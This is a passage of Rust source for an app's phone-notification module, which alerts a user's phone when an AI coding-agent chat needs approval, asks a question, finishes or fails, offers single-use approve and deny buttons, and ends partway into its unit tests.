use std::collections::HashMap;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::mpsc::RecvTimeoutError;
use std::sync::{Arc, Mutex, MutexGuard, mpsc};
use std::thread;
use std::time::{Duration, Instant};

use base64::Engine;
use base64::engine::general_purpose::STANDARD;
use rusqlite::{Connection, OptionalExtension};
use serde::Serialize;
use serde_json::Value;

use crate::chat_viewers::{ChatViewer, ChatViewers};
use crate::chats::{Chat, ChatState};
use crate::error::{AppError, AppResult};
use crate::held_alerts::{HeldAlerts, PendingAlert};
use crate::hive::Hive;
use crate::phone_approvals::{ApprovalTokens, PhoneApprovals, PhoneDecision};
use crate::protocol::clipped;
use crate::push::{
    AlertPush, PushDevice, PushReport, PushTransport, forget_push_devices, push_alert, push_alerts, push_devices,
};
use crate::settings::stored_setting;

pub const PHONE_NOTIFICATIONS_SETTING: &str = "phoneNotifications";
pub const NTFY_URL_SETTING: &str = "phoneNotificationsUrl";
pub const NTFY_TOKEN_SETTING: &str = "phoneNotificationsToken";
const ENABLED: &str = "true";
const SEND_TIMEOUT: Duration = Duration::from_secs(5);
const SLEEP_FLUSH_BUDGET: Duration = Duration::from_secs(8);
const OUT_OF_TIME: &str = "ntfy: ran out of time before the Mac went to sleep";
const URL_SCHEMES: [&str; 2] = ["http://", "https://"];
const INVALID_URL: &str = "the notification server URL must start with http:// or https://";
const TITLE_SEPARATOR: &str = " · ";
const CHAT_LINK: &str = "exarch://open";
const NOTIFICATION_ICON: &str = "https://raw.githubusercontent.com/onyxhive/exarch/main/src-tauri/icons/128x128@2x.png";
const TEST_TITLE: &str = "Exarch";
const TEST_BODY: &str = "Phone notifications work";
const TEST_TAG: &str = "bell";
const APPROVE_LABEL: &str = "Approve";
const DENY_LABEL: &str = "Deny";
const MAX_SUBJECT_CHARS: usize = 200;
const WAITING_ALERT_LIFETIME: Duration = Duration::from_secs(60 * 60);
const SETTLED_ALERT_LIFETIME: Duration = Duration::from_secs(24 * 60 * 60);
const PUSH_THREAD: &str = "phone-push";
const HELD_ALERT_CHECK: Duration = Duration::from_secs(25);
const BIDI_CONTROLS: [char; 11] = [
    '\u{200e}', '\u{200f}', '\u{202a}', '\u{202b}', '\u{202c}', '\u{202d}', '\u{202e}', '\u{2066}', '\u{2067}',
    '\u{2068}', '\u{2069}',
];

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct NtfyTarget {
    url: String,
    token: String,
}

impl NtfyTarget {
    pub fn new(url: &str, token: &str) -> AppResult<NtfyTarget> {
        let url = url.trim();
        if !URL_SCHEMES.iter().any(|scheme| url.starts_with(scheme)) {
            return Err(AppError::Invalid(INVALID_URL.into()));
        }
        Ok(NtfyTarget { url: url.to_string(), token: token.trim().to_string() })
    }

    pub fn url(&self) -> &str {
        &self.url
    }

    fn authorization(&self) -> Option<String> {
        (!self.token.is_empty()).then(|| format!("Bearer {}", self.token))
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Alert {
    Approval,
    Question,
    Finished,
    Failed,
}

impl Alert {
    pub fn after(previous: Option<ChatState>, current: ChatState) -> Option<Alert> {
        let was_turn_active = previous.is_some_and(ChatState::is_turn_active);
        if !was_turn_active || previous == Some(current) {
            return None;
        }
        match current {
            ChatState::Permission => Some(Alert::Approval),
            ChatState::Question => Some(Alert::Question),
            ChatState::Review => Some(Alert::Finished),
            ChatState::Failed => Some(Alert::Failed),
            ChatState::Running | ChatState::Done => None,
        }
    }

    fn body(self, tool: Option<&str>, subject: Option<&str>) -> String {
        match (self, tool, subject) {
            (Alert::Approval, Some(tool), Some(subject)) => format!("Needs your approval: {tool}\n{subject}"),
            (Alert::Approval, Some(tool), None) => format!("Needs your approval: {tool}"),
            (Alert::Approval, None, _) => "Needs your approval".into(),
            (Alert::Question, _, _) => "Asked a question".into(),
            (Alert::Finished, _, _) => "Finished".into(),
            (Alert::Failed, _, _) => "Failed".into(),
        }
    }

    fn push_lifetime(self) -> Duration {
        match self {
            Alert::Approval | Alert::Question => WAITING_ALERT_LIFETIME,
            Alert::Finished | Alert::Failed => SETTLED_ALERT_LIFETIME,
        }
    }

    fn tag(self) -> &'static str {
        match self {
            Alert::Approval => "warning",
            Alert::Question => "question",
            Alert::Finished => "white_check_mark",
            Alert::Failed => "x",
        }
    }

    fn priority(self) -> &'static str {
        match self {
            Alert::Approval | Alert::Question => "high",
            Alert::Finished | Alert::Failed => "default",
        }
    }
}

pub struct PendingApproval<'a> {
    pub request_id: &'a str,
    pub tool: Option<&'a str>,
    pub input: Option<&'a Value>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ApprovalSubject {
    pub text: String,
    pub is_complete: bool,
}

fn is_hidden_char(character: char) -> bool {
    character.is_control() || BIDI_CONTROLS.contains(&character)
}

fn subject_field(tool: &str) -> Option<&'static str> {
    match tool {
        "Bash" => Some("command"),
        "Write" | "Edit" | "MultiEdit" | "Read" => Some("file_path"),
        "NotebookEdit" => Some("notebook_path"),
        "WebFetch" => Some("url"),
        "WebSearch" => Some("query"),
        _ => None,
    }
}

impl ApprovalSubject {
    pub fn of(approval: &PendingApproval<'_>) -> Option<ApprovalSubject> {
        let field = subject_field(approval.tool?)?;
        let raw = approval.input?.get(field)?.as_str()?.trim();
        if raw.is_empty() {
            return None;
        }
        let has_hidden_chars = raw.chars().any(is_hidden_char);
        let visible: String =
            raw.chars().map(|character| if is_hidden_char(character) { ' ' } else { character }).collect();
        let is_complete = !has_hidden_chars && visible.chars().count() <= MAX_SUBJECT_CHARS;
        Some(ApprovalSubject { text: clipped(&visible, MAX_SUBJECT_CHARS), is_complete })
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ApprovalButtons {
    pub url: String,
    pub tokens: ApprovalTokens,
    pub offers_approve: bool,
}

impl ApprovalButtons {
    fn header(&self) -> String {
        let approve = self.offers_approve.then_some((APPROVE_LABEL, &self.tokens.approve));
        approve
            .into_iter()
            .chain([(DENY_LABEL, &self.tokens.deny)])
            .map(|(label, token)| {
                format!("http, {label}, {}, method=POST, body={}, clear=true", self.url, token.as_str())
            })
            .collect::<Vec<_>>()
            .join("; ")
    }
}

pub struct AlertContext<'a> {
    pub workspace: &'a str,
    pub chat: &'a Chat,
    pub tool: Option<&'a str>,
    pub subject: Option<&'a str>,
    pub link_host: Option<&'a str>,
}

impl AlertContext<'_> {
    fn title(&self) -> String {
        if self.workspace.is_empty() {
            return self.chat.title.clone();
        }
        format!("{}{TITLE_SEPARATOR}{}", self.workspace, self.chat.title)
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AlertApproval {
    pub request_id: String,
    pub offers_approve: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PhoneAlert {
    pub chat_id: String,
    pub kind: Alert,
    pub title: String,
    pub body: String,
    pub approval: Option<AlertApproval>,
}

impl PhoneAlert {
    pub fn of(alert: Alert, context: &AlertContext<'_>, approval: Option<AlertApproval>) -> PhoneAlert {
        PhoneAlert {
            chat_id: context.chat.id.clone(),
            kind: alert,
            title: context.title(),
            body: alert.body(context.tool, context.subject),
            approval,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PhoneNotification {
    pub title: String,
    pub body: String,
    pub tag: &'static str,
    pub priority: &'static str,
    pub click: Option<String>,
    pub buttons: Option<ApprovalButtons>,
}

impl PhoneNotification {
    pub fn of(alert: Alert, context: &AlertContext<'_>) -> PhoneNotification {
        PhoneNotification {
            title: context.title(),
            body: alert.body(context.tool, context.subject),
            tag: alert.tag(),
            priority: alert.priority(),
            click: context.link_host.map(|host| format!("{CHAT_LINK}?host={host}&chat={}", context.chat.id)),
            buttons: None,
        }
    }

    fn test() -> PhoneNotification {
        PhoneNotification {
            title: TEST_TITLE.into(),
            body: TEST_BODY.into(),
            tag: TEST_TAG,
            priority: "default",
            click: None,
            buttons: None,
        }
    }

    pub fn headers(&self) -> Vec<(&'static str, String)> {
        let mut headers = vec![
            ("Title", header_safe(&self.title)),
            ("Tags", self.tag.to_string()),
            ("Priority", self.priority.to_string()),
            ("Icon", NOTIFICATION_ICON.to_string()),
        ];
        if let Some(click) = &self.click {
            headers.push(("Click", click.clone()));
        }
        if let Some(buttons) = &self.buttons {
            headers.push(("Actions", buttons.header()));
        }
        headers
    }
}

fn header_safe(text: &str) -> String {
    if text.bytes().all(|byte| matches!(byte, b' '..=b'~')) {
        return text.to_string();
    }
    format!("=?UTF-8?B?{}?=", STANDARD.encode(text))
}

pub trait NotificationSender: Send + Sync {
    fn send(&self, target: &NtfyTarget, notification: &PhoneNotification, timeout: Duration) -> AppResult<()>;
}

pub struct NtfySender {
    agent: ureq::Agent,
}

impl Default for NtfySender {
    fn default() -> Self {
        NtfySender { agent: ureq::Agent::new() }
    }
}

impl NotificationSender for NtfySender {
    fn send(&self, target: &NtfyTarget, notification: &PhoneNotification, timeout: Duration) -> AppResult<()> {
        let mut request = self.agent.post(&target.url).timeout(timeout);
        if let Some(authorization) = target.authorization() {
            request = request.set("Authorization", &authorization);
        }
        for (name, value) in notification.headers() {
            request = request.set(name, &value);
        }
        request.send_string(&notification.body).map_err(|error| AppError::Agent(format!("ntfy: {error}")))?;
        Ok(())
    }
}

fn locked<T>(mutex: &Mutex<T>) -> MutexGuard<'_, T> {
    mutex.lock().unwrap_or_else(|poisoned| poisoned.into_inner())
}

fn workspace_name(connection: &Connection, workspace_id: &str) -> AppResult<String> {
    let name = connection
        .query_row("SELECT name FROM workspaces WHERE id = ?1", [workspace_id], |row| row.get(0))
        .optional()?;
    Ok(name.unwrap_or_default())
}

type PresenceCheck = Arc<dyn Fn() -> bool + Send + Sync>;
type SharedPresence = Arc<Mutex<Option<PresenceCheck>>>;

struct ChatAlert<'a> {
    alert: Alert,
    chat: &'a Chat,
    workspace: String,
    approval: Option<&'a PendingApproval<'a>>,
    subject: Option<ApprovalSubject>,
}

impl ChatAlert<'_> {
    fn context<'b>(&'b self, link_host: Option<&'b str>) -> AlertContext<'b> {
        AlertContext {
            workspace: &self.workspace,
            chat: self.chat,
            tool: self.approval.and_then(|approval| approval.tool),
            subject: self.subject.as_ref().map(|subject| subject.text.as_str()),
            link_host,
        }
    }

    fn pending_approval(&self) -> Option<&PendingApproval<'_>> {
        self.approval.filter(|_| self.alert == Alert::Approval)
    }

    fn offers_approve(&self) -> bool {
        self.subject.as_ref().is_some_and(|subject| subject.is_complete)
    }

    fn phone_alert(&self) -> PhoneAlert {
        let approval = self.pending_approval().map(|approval| AlertApproval {
            request_id: approval.request_id.to_string(),
            offers_approve: self.offers_approve(),
        });
        PhoneAlert::of(self.alert, &self.context(None), approval)
    }
}

struct AlertDelivery {
    alert: PhoneAlert,
    phones: Vec<PushDevice>,
    ntfy: Option<(NtfyTarget, PhoneNotification)>,
}

impl AlertDelivery {
    fn has_recipients(&self) -> bool {
        !self.phones.is_empty() || self.ntfy.is_some()
    }

    fn push(&self) -> AlertPush<'_, PhoneAlert> {
        AlertPush { phones: &self.phones, alert: &self.alert, lifetime: self.alert.kind.push_lifetime() }
    }
}

type UnregisteredTokens = Arc<Mutex<Vec<String>>>;

fn note_push_report(report: AppResult<PushReport>, unregistered: &UnregisteredTokens) -> AppResult<()> {
    let report = report.inspect_err(|error| eprintln!("phone push failed: {error}"))?;
    for error in &report.errors {
        eprintln!("phone push failed: {error}");
    }
    locked(unregistered).extend(report.unregistered);
    Ok(())
}

fn send_ntfy(sender: Arc<dyn NotificationSender>, target: NtfyTarget, notification: PhoneNotification) {
    thread::spawn(move || {
        if let Err(error) = sender.send(&target, &notification, SEND_TIMEOUT) {
            eprintln!("phone notification failed: {error}");
        }
    });
}

fn time_left_until(deadline: Instant) -> Option<Duration> {
    Some(deadline.saturating_duration_since(Instant::now())).filter(|left| !left.is_zero())
}

fn cancelling_viewers(held: &HeldAlerts<AlertDelivery>) -> ChatViewers {
    let held = held.clone();
    ChatViewers::telling(move |chat_id| held.cancel(chat_id))
}

type ApprovalUrl = Arc<Mutex<Option<String>>>;

struct Courier {
    sender: Arc<dyn NotificationSender>,
    push: Arc<dyn PushTransport>,
    unregistered: UnregisteredTokens,
    held: HeldAlerts<AlertDelivery>,
    viewers: ChatViewers,
    desktop_viewers: ChatViewers,
    presence: SharedPresence,
    approval_url: ApprovalUrl,
    approvals: Arc<PhoneApprovals>,
}

impl Courier {
    fn is_user_at_machine(&self) -> bool {
        let presence = locked(&self.presence).clone();
        presence.is_some_and(|is_present| is_present())
    }

    fn deliver_or_hold(&self, pending: PendingAlert<AlertDelivery>) {
        if self.is_user_at_machine() {
            return self.hold_unless_on_screen(pending);
        }
        self.send_held();
        self.send(pending.delivery);
    }

    fn hold_unless_on_screen(&self, pending: PendingAlert<AlertDelivery>) {
        if self.desktop_viewers.is_viewed(&pending.chat_id) || self.viewers.is_viewed(&pending.chat_id) {
            return;
        }
        self.held.hold(pending, Instant::now());
    }

    fn release_held_once_away(&self) {
        self.held.forget_expired(Instant::now());
        if self.held.is_empty() || self.is_user_at_machine() {
            return;
        }
        self.send_held();
    }

    fn send_held(&self) {
        for pending in self.held.release(Instant::now()) {
            self.send(pending.delivery);
        }
    }

    fn send_held_before(&self, deadline: Instant) {
        let unseen: Vec<PendingAlert<AlertDelivery>> = self
            .held
            .release(Instant::now())
            .into_iter()
            .filter(|pending| !self.viewers.is_viewed(&pending.chat_id))
            .collect();
        let is_pushed = self.push_together_before(&unseen, deadline).is_ok();
        for mut pending in unseen {
            if is_pushed {
                pending.delivery.phones.clear();
            }
            if self.send_ntfy_before(&pending.delivery, deadline).is_ok() {
                pending.delivery.ntfy = None;
            }
            if pending.delivery.has_recipients() {
                self.held.hold(pending, Instant::now());
            }
        }
    }

    fn push_together_before(&self, pending: &[PendingAlert<AlertDelivery>], deadline: Instant) -> AppResult<()> {
        let pushes: Vec<AlertPush<'_, PhoneAlert>> =
            pending.iter().map(|pending| pending.delivery.push()).filter(|push| !push.phones.is_empty()).collect();
        if pushes.is_empty() {
            return Ok(());
        }
        let time_left = deadline.saturating_duration_since(Instant::now());
        note_push_report(push_alerts(self.push.as_ref(), &pushes, time_left), &self.unregistered)
    }

    fn send_ntfy_before(&self, delivery: &AlertDelivery, deadline: Instant) -> AppResult<()> {
        let Some((target, notification)) = &delivery.ntfy else { return Ok(()) };
        let time_left = time_left_until(deadline).ok_or_else(|| AppError::Agent(OUT_OF_TIME.into()))?;
        let buttons = self.buttons_for(&delivery.alert);
        let notification = PhoneNotification { buttons, ..notification.clone() };
        self.sender
            .send(target, &notification, time_left)
            .inspect_err(|error| eprintln!("phone notification failed: {error}"))
    }

    fn send(&self, delivery: AlertDelivery) {
        if self.viewers.is_viewed(&delivery.alert.chat_id) {
            return;
        }
        if !delivery.phones.is_empty() {
            let _ = note_push_report(push_alert(self.push.as_ref(), &delivery.push()), &self.unregistered);
        }
        if let Some((target, notification)) = delivery.ntfy {
            let buttons = self.buttons_for(&delivery.alert);
            send_ntfy(Arc::clone(&self.sender), target, PhoneNotification { buttons, ..notification });
        }
    }

    fn buttons_for(&self, alert: &PhoneAlert) -> Option<ApprovalButtons> {
        let approval = alert.approval.as_ref()?;
        let url = locked(&self.approval_url).clone()?;
        let tokens = self.approvals.issue(&alert.chat_id, &approval.request_id).ok()?;
        Some(ApprovalButtons { url, tokens, offers_approve: approval.offers_approve })
    }
}

fn deliver_in_order(alerts: mpsc::Receiver<PendingAlert<AlertDelivery>>, courier: Arc<Courier>, check_every: Duration) {
    loop {
        match alerts.recv_timeout(check_every) {
            Ok(pending) => courier.deliver_or_hold(pending),
            Err(RecvTimeoutError::Timeout) => courier.release_held_once_away(),
            Err(RecvTimeoutError::Disconnected) => return,
        }
    }
}

fn started_push_worker(courier: Arc<Courier>, check_every: Duration) -> mpsc::Sender<PendingAlert<AlertDelivery>> {
    let (alerts, queued) = mpsc::channel();
    let spawned =
        thread::Builder::new().name(PUSH_THREAD.into()).spawn(move || deliver_in_order(queued, courier, check_every));
    if let Err(error) = spawned {
        eprintln!("phone alerts are off, the alert thread did not start: {error}");
    }
    alerts
}

pub struct Notifier {
    sender: Arc<dyn NotificationSender>,
    courier: Arc<Courier>,
    pending_alerts: mpsc::Sender<PendingAlert<AlertDelivery>>,
    unregistered: UnregisteredTokens,
    alerts_always: AtomicBool,
    fixed_target: Mutex<Option<NtfyTarget>>,
    link_host: Mutex<Option<String>>,
    last_states: Mutex<HashMap<String, ChatState>>,
    approval_url: ApprovalUrl,
    approvals: Arc<PhoneApprovals>,
    viewers: ChatViewers,
    desktop_viewers: ChatViewers,
    held: HeldAlerts<AlertDelivery>,
    presence: SharedPresence,
}

impl Notifier {
    pub fn new(sender: Arc<dyn NotificationSender>, push: Arc<dyn PushTransport>) -> Notifier {
        Notifier::checking_held_alerts_every(sender, push, HELD_ALERT_CHECK)
    }

    fn checking_held_alerts_every(
        sender: Arc<dyn NotificationSender>,
        push: Arc<dyn PushTransport>,
        check_every: Duration,
    ) -> Notifier {
        let unregistered = UnregisteredTokens::default();
        let held = HeldAlerts::default();
        let presence = SharedPresence::default();
        let viewers = cancelling_viewers(&held);
        let desktop_viewers = cancelling_viewers(&held);
        let approval_url = ApprovalUrl::default();
        let approvals = Arc::new(PhoneApprovals::default());
        let courier = Arc::new(Courier {
            sender: Arc::clone(&sender),
            push,
            unregistered: Arc::clone(&unregistered),
            held: held.clone(),
            viewers: viewers.clone(),
            desktop_viewers: desktop_viewers.clone(),
            presence: Arc::clone(&presence),
            approval_url: Arc::clone(&approval_url),
            approvals: Arc::clone(&approvals),
        });
        Notifier {
            sender,
            pending_alerts: started_push_worker(Arc::clone(&courier), check_every),
            courier,
            unregistered,
            alerts_always: AtomicBool::new(false),
            fixed_target: Mutex::new(None),
            link_host: Mutex::new(None),
            last_states: Mutex::new(HashMap::new()),
            approval_url,
            approvals,
            viewers,
            desktop_viewers,
            held,
            presence,
        }
    }

    fn alert_on_change(&self, chat: &Chat) -> Option<Alert> {
        let previous = locked(&self.last_states).insert(chat.id.clone(), chat.state);
        if previous != Some(chat.state) {
            self.held.supersede(&chat.id);
        }
        Alert::after(previous, chat.state)
    }

    fn is_enabled(&self, connection: &Connection) -> bool {
        locked(&self.fixed_target).is_some()
            || matches!(stored_setting(connection, PHONE_NOTIFICATIONS_SETTING), Ok(Some(value)) if value == ENABLED)
    }

    fn forget_unregistered_phones(&self, connection: &Connection) {
        let unregistered = std::mem::take(&mut *locked(&self.unregistered));
        if let Err(error) = forget_push_devices(connection, &unregistered) {
            eprintln!("could not forget unregistered phones: {error}");
        }
    }

    fn configured_target(&self, connection: &Connection) -> AppResult<NtfyTarget> {
        if let Some(fixed) = locked(&self.fixed_target).clone() {
            return Ok(fixed);
        }
        let url = stored_setting(connection, NTFY_URL_SETTING)?.unwrap_or_default();
        let token = stored_setting(connection, NTFY_TOKEN_SETTING)?.unwrap_or_default();
        NtfyTarget::new(&url, &token)
    }

    fn delivery_for(
        &self,
        connection: &Connection,
        chat: &Chat,
        approval: Option<&PendingApproval<'_>>,
    ) -> Option<AlertDelivery> {
        let alert = self.alert_on_change(chat)?;
        if self.viewers.is_viewed(&chat.id) {
            return None;
        }
        let is_enabled = self.is_enabled(connection);
        if !is_enabled && !self.alerts_always.load(Ordering::SeqCst) {
            return None;
        }
        let chat_alert = ChatAlert {
            alert,
            chat,
            workspace: workspace_name(connection, &chat.workspace_id).unwrap_or_default(),
            approval,
            subject: approval.and_then(ApprovalSubject::of),
        };
        let ntfy = if is_enabled { self.ntfy_for(connection, &chat_alert) } else { None };
        self.forget_unregistered_phones(connection);
        let phones = push_devices(connection).unwrap_or_default();
        Some(AlertDelivery { alert: chat_alert.phone_alert(), phones, ntfy })
    }

    fn ntfy_for(&self, connection: &Connection, chat_alert: &ChatAlert<'_>) -> Option<(NtfyTarget, PhoneNotification)> {
        let target = self.configured_target(connection).ok()?;
        let link_host = locked(&self.link_host).clone();
        Some((target, PhoneNotification::of(chat_alert.alert, &chat_alert.context(link_host.as_deref()))))
    }

    pub fn notify(&self, connection: &Connection, chat: &Chat, approval: Option<&PendingApproval<'_>>) {
        let Some(delivery) = self.delivery_for(connection, chat, approval) else { return };
        if !delivery.has_recipients() {
            return;
        }
        let pending = PendingAlert { chat_id: chat.id.clone(), change: self.held.latest_change(&chat.id), delivery };
        let _ = self.pending_alerts.send(pending);
    }

    pub fn alert_always(&self) {
        self.alerts_always.store(true, Ordering::SeqCst);
    }

    pub fn chat_viewer(&self) -> ChatViewer {
        self.viewers.viewer()
    }

    pub fn desktop_chat_viewer(&self) -> ChatViewer {
        self.desktop_viewers.viewer()
    }

    pub fn drop_held_alert(&self, chat_id: &str) {
        self.held.supersede(chat_id);
    }

    pub fn send_held_alerts_now(&self) {
        self.courier.send_held_before(Instant::now() + SLEEP_FLUSH_BUDGET);
    }

    #[cfg(test)]
    pub(crate) fn latest_alert_change(&self, chat_id: &str) -> u64 {
        self.held.latest_change(chat_id)
    }

    pub fn hold_while(&self, is_user_at_machine: impl Fn() -> bool + Send + Sync + 'static) {
        *locked(&self.presence) = Some(Arc::new(is_user_at_machine));
    }

    pub fn send_test(&self, target: &NtfyTarget) -> AppResult<()> {
        self.sender.send(target, &PhoneNotification::test(), SEND_TIMEOUT)
    }

    pub fn use_fixed_target(&self, target: NtfyTarget) {
        *locked(&self.fixed_target) = Some(target);
    }

    pub fn use_link_host(&self, host: Option<String>) {
        *locked(&self.link_host) = host;
    }

    pub fn accept_approvals_at(&self, url: String) {
        *locked(&self.approval_url) = Some(url);
    }

    pub fn stop_approvals(&self) {
        *locked(&self.approval_url) = None;
        self.approvals.revoke_all();
    }

    #[cfg(test)]
    pub(crate) fn issue_approval(&self, chat_id: &str, request_id: &str) -> AppResult<ApprovalTokens> {
        self.approvals.issue(chat_id, request_id)
    }

    pub fn redeem_approval(&self, presented: &str) -> AppResult<PhoneDecision> {
        self.approvals.redeem(presented)
    }

    pub fn revoke_approval(&self, chat_id: &str, request_id: &str) {
        self.approvals.revoke(chat_id, request_id);
    }

    pub fn revoke_chat_approvals(&self, chat_id: &str) {
        self.approvals.revoke_chat(chat_id);
    }
}

impl Hive {
    pub fn send_phone_notifications_to(&self, target: NtfyTarget) {
        self.notifier().use_fixed_target(target);
    }

    pub fn link_phone_notifications_to(&self, host: Option<String>) {
        self.notifier().use_link_host(host);
    }

    pub fn accept_phone_approvals_at(&self, url: String) {
        self.notifier().accept_approvals_at(url);
    }

    pub fn stop_phone_approvals(&self) {
        self.notifier().stop_approvals();
    }

    pub fn chat_viewer(&self) -> ChatViewer {
        self.notifier().chat_viewer()
    }

    pub fn desktop_chat_viewer(&self) -> ChatViewer {
        self.notifier().desktop_chat_viewer()
    }

    pub fn hold_phone_alerts_while(&self, is_user_at_machine: impl Fn() -> bool + Send + Sync + 'static) {
        self.notifier().hold_while(is_user_at_machine);
    }

    pub fn send_held_phone_alerts_now(&self) {
        self.notifier().send_held_alerts_now();
    }

    pub fn always_alert_phones(&self) {
        self.notifier().alert_always();
    }

    pub fn send_test_phone_notification(&self) -> AppResult<()> {
        let target = self.notifier().configured_target(&self.db().connection())?;
        self.notifier().send_test(&target)
    }
}

#[cfg(test)]
mod tests {
    use std::sync::mpsc;

    use serde_json::json;

    use super::*;
    use crate::chats::{AgentCommand, Provider};
    use crate::db::Db;
    use crate::push::tests::{FakeExpo, KEY, TOKEN, fake_expo, opened, registration};
    use crate::push::{PushRegistration, save_push_device};
    use crate::settings::store_setting;
    use crate::workspaces::{ensure_default_workspace, workspaces};

    const URL: &str = "http://exarch.example.ts.net:2586/hive";
    const APPROVAL_URL: &str = "http://100.64.0.1:7878/phone-approval";
    const RECEIVE_TIMEOUT: Duration = Duration::from_secs(2);

    struct Recorder(Mutex<mpsc::Sender<(NtfyTarget, PhoneNotification)>>);

    impl NotificationSender for Recorder {
        fn send(&self, target: &NtfyTarget, notification: &PhoneNotification, _: Duration) -> AppResult<()> {
            let _ = locked(&self.0).send((target.clone(), notification.clone()));
            Ok(())
        }
    }

    const GONE_TOKEN: &str = "ExponentPushToken[gone]";
    const HIVE_ID: &str = "h1";

    type Sent = mpsc::Receiver<(NtfyTarget, PhoneNotification)>;
    type Pushed = mpsc::Receiver<Value>;

    fn pushing_notifier() -> (Notifier, Sent, Pushed) {
        let (sent, received) = mpsc::channel();
        let (expo, pushed) = fake_expo(&[GONE_TOKEN]);
        (Notifier::new(Arc::new(Recorder(Mutex::new(sent))), Arc::new(expo)), received, pushed)
    }

    fn recording_notifier() -> (Notifier, Sent) {
        let (notifier, sent, _) = pushing_notifier();
        (notifier, sent)
    }

    fn register_phone(connection: &Connection, registration: &PushRegistration) {
        save_push_device(connection, &PushDevice::try_from(registration).unwrap()).unwrap();
    }

    fn with_phone(db: &Db) {
        register_phone(&db.connection(), &registration(TOKEN, &KEY, HIVE_ID));
    }

    fn next_pushed_alert(pushed: &Pushed) -> Value {
        let body = pushed.recv_timeout(RECEIVE_TIMEOUT).unwrap();
        opened(&KEY, &body[0]["data"])
    }

    fn quiet_db() -> (Db, String) {
        let db = Db::open_in_memory().unwrap();
        let workspace_id = {
            let connection = db.connection();
            ensure_default_workspace(&connection).unwrap();
            workspaces(&connection).unwrap()[0].id.clone()
        };
        (db, workspace_id)
    }

    fn chat(workspace_id: &str, state: ChatState) -> Chat {
        Chat {
            id: "chat-1".into(),
            workspace_id: workspace_id.into(),
            project_id: "p1".into(),
            provider: Provider::Claude,
            command: AgentCommand::Claude,
            model: "opus".into(),
            effort: "high".into(),
            permission_mode: crate::chats::PermissionMode::Default,
            is_fast_mode: false,
            is_ultracode: false,
            agent: String::new(),
            session_id: "s1".into(),
            title: "Fix the login bug".into(),
            state,
            created_at: 0,
            updated_at: 0,
            last_user_message_at: 0,
            branch: None,
            worktree_path: None,
            is_worktree_removed: false,
        }
    }

    fn enabled_db() -> (Db, String) {
        let (db, workspace_id) = quiet_db();
        {
            let connection = db.connection();
            store_setting(&connection, PHONE_NOTIFICATIONS_SETTING, ENABLED).unwrap();
            store_setting(&connection, NTFY_URL_SETTING, URL).unwrap();
            store_setting(&connection, NTFY_TOKEN_SETTING, "tk_secret").unwrap();
        }
        (db, workspace_id)
    }

    #[test]
    fn alerts_only_when_a_running_turn_needs_the_user_or_ends() {
        use ChatState::*;
        let cases = [
            (Some(Running), Permission, Some(Alert::Approval)),
            (Some(Running), Question, Some(Alert::Question)),
            (Some(Running), Review, Some(Alert::Finished)),
            (Some(Permission), Failed, Some(Alert::Failed)),
            (Some(Question), Review, Some(Alert::Finished)),
            (Some(Permission), Permission, None),
            (Some(Permission), Running, None),
            (Some(Running), Done, None),
            (Some(Review), Failed, None),
            (Some(Done), Review, None),
            (None, Review, None),
            (None, Permission, None),
        ];
        for (previous, current, expected) in cases {
            assert_eq!(Alert::after(previous, current), expected, "{previous:?} -> {current:?}");
        }
    }

    #[test]
    fn builds_a_payload_with_the_workspace_title_and_a_link_back_to_the_chat() {
        let chat = chat("w1", ChatState::Permission);
        let context = AlertContext {
            workspace: "Work",
            chat: &chat,
            tool: Some("Bash"),
            subject: None,
            link_host: Some("mac.ts.net"),
        };
        assert_eq!(
            PhoneNotification::of(Alert::Approval, &context),
            PhoneNotification {
                title: "Work · Fix the login bug".into(),
                body: "Needs your approval: Bash".into(),
                tag: "warning",
                priority: "high",
                click: Some("exarch://open?host=mac.ts.net&chat=chat-1".into()),
                buttons: None,
            }
        );
        let unlinked = AlertContext { workspace: "", chat: &chat, tool: None, subject: None, link_host: None };
        let finished = PhoneNotification::of(Alert::Finished, &unlinked);
        assert_eq!((finished.title.as_str(), finished.body.as_str()), ("Fix the login bug", "Finished"));
        assert_eq!((finished.priority, finished.click), ("default", None));
        assert_eq!(PhoneNotification::of(Alert::Question, &unlinked).body, "Asked a question");
        assert_eq!(PhoneNotification::of(Alert::Failed, &unlinked).body, "Failed");
    }

    #[test]
    fn encodes_titles_that_plain_http_headers_cannot_carry() {
        let notification = PhoneNotification {
            title: "Work · Fix".into(),
            body: String::new(),
            tag: "x",
            priority: "default",
            click: Some("exarch://open?host=h&chat=c".into()),
            buttons: None,
        };
        let headers = notification.headers();
        assert_eq!(headers[0], ("Title", format!("=?UTF-8?B?{}?=", STANDARD.encode("Work · Fix"))));
        assert_eq!(headers[3], ("Icon", NOTIFICATION_ICON.into()));
        assert_eq!(headers[4], ("Click", "exarch://open?host=h&chat=c".into()));
        assert_eq!(header_safe("Plain title"), "Plain title");
        assert!(header_safe("line\nbreak").starts_with("=?UTF-8?B?"));
    }

    #[test]
    fn sends_one_notification_per_transition_to_the_configured_server() {
        let (db, workspace_id) = enabled_db();
        let (notifier, received) = recording_notifier();
        notifier.use_link_host(Some("mac.example.ts.net".into()));
        let connection = db.connection();
        let input = json!({"file_path": "src/app.ts"});
        let approval = PendingApproval { request_id: "r1", tool: Some("Edit"), input: Some(&input) };
        for state in [ChatState::Running, ChatState::Permission, ChatState::Permission] {
            notifier.notify(&connection, &chat(&workspace_id, state), Some(&approval));
        }
        let (target, notification) = received.recv_timeout(RECEIVE_TIMEOUT).unwrap();
        assert_eq!(target, NtfyTarget::new(URL, "tk_secret").unwrap());
        assert_eq!(target.authorization().as_deref(), Some("Bearer tk_secret"));
        assert_eq!(notification.title, "Personal · Fix the login bug");
        assert_eq!(notification.body, "Needs your approval: Edit\nsrc/app.ts");
        assert_eq!(notification.buttons, None);
        assert!(received.recv_timeout(Duration::from_millis(200)).is_err());
    }

    #[test]
    fn an_approval_alert_carries_single_use_approve_and_deny_buttons_beside_the_chat_link() {
        let (db, workspace_id) = enabled_db();
        let (notifier, received) = recording_notifier();
